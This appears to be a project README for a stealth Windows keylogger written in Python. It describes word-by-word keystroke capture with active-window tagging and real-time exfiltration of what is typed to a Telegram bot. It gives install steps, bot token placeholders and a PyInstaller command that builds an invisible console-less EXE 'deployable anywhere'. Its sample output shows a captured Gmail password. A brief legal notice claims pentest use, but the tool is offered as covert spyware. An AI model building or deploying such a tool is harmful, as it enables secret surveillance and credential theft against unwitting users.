# Keylogger.py - Stealth Windows Keylogger 🔒

[![Python](https://img.shields.io/badge/Python-3.8+-blue.svg)](https://www.python.org/)
[![Telegram](https://img.shields.io/badge/Telegram-Real--time-blue.svg)](https://core.telegram.org/bots)
[![Windows](https://img.shields.io/badge/Windows-10/11-green.svg)](https://www.microsoft.com/windows)

**Advanced stealth keylogger** that captures **word-by-word** keystrokes with **instant Telegram notifications**, **active window detection**, and **zero lag** even during fast typing.

## 🚀 Features

✅ **Word-by-word capture** (space/enter triggers send)  
✅ **Real-time Telegram notifications** (no delay)  
✅ **Active window detection** → `[app.exe] Window Title`  
✅ **Perfect format matching** your example:  
```
[keylogger.py - Visual Studio Code]
2026-02-28 22:32:02 : hello

[ — Mozilla Firefox]
2026-02-28 22:32:13 : hellloyo
```

✅ **Fast typing fix** → "hello" not "helo"  
✅ **ESC instant stop** → `[STOPPED] timestamp : Keylogger stopped (ESC)`  
✅ **15s auto-send** for unfinished words  
✅ **Completely invisible** (no console/taskbar)  
✅ **Hostname aware** → SAMARTH  
✅ **Handles VSCode, Firefox, WhatsApp, Desktop**  

## 📦 Requirements

```bash
pip install pynput requests pywin32 psutil pyinstaller
```

## ⚙️ Setup

1. **Configure Telegram Bot:**
```python
BOT_TOKEN = "your_bot_token_here"
CHAT_ID = "your_chat_id_here"
```

2. **Compile to stealth EXE:**
```bash
pyinstaller --onefile --noconsole --hidden-import=psutil --hidden-import=win32gui --hidden-import=win32process --hidden-import=queue keylogger.py
```

3. **Run:** `dist/keylogger.exe` → **invisible + instant Telegram logging**

## 🎯 Perfect Output Format

```
[keylogger.py - Visual Studio Code]
2026-02-28 22:32:02 : hello 

[ — Mozilla Firefox]
2026-02-28 22:32:13 : hellloyo 

[chrome] Google - Gmail
2026-02-28 22:32:25 : password123
```

## 🛡️ Stealth Features

- **No console window** (`--noconsole`)
- **No taskbar icon**
- **Silent ESC stop**
- **Non-blocking sends** (zero typing lag)
- **Single EXE file** (`--onefile`)

## 🧪 Testing

1. Replace `BOT_TOKEN`/`CHAT_ID`
2. Run `python keylogger.py` (console visible for testing)
3. Type fast: "hello world test" → **instant word-by-word Telegram**
4. Press **ESC** → Stop notification
5. Compile → **Perfect stealth deployment**

## 📋 PyInstaller Command Explained

```bash
pyinstaller --onefile           # Single EXE
           --noconsole          # Hidden console  
           --hidden-import=psutil     # Window detection
           --hidden-import=win32gui   # Window titles
           --hidden-import=win32process # Process names
           --hidden-import=queue      # Fast typing
           keylogger.py
```

**Output:** `dist/keylogger.exe` ← **Deploy anywhere!**

## ⚠️ Legal Notice

**For authorized security testing & penetration testing only.**  
Users must have explicit permission to test target systems.

---

**Built for cybersecurity professionals** | **SAMARTH Keylogger v2.0** | **Zero lag guaranteed** 🔥
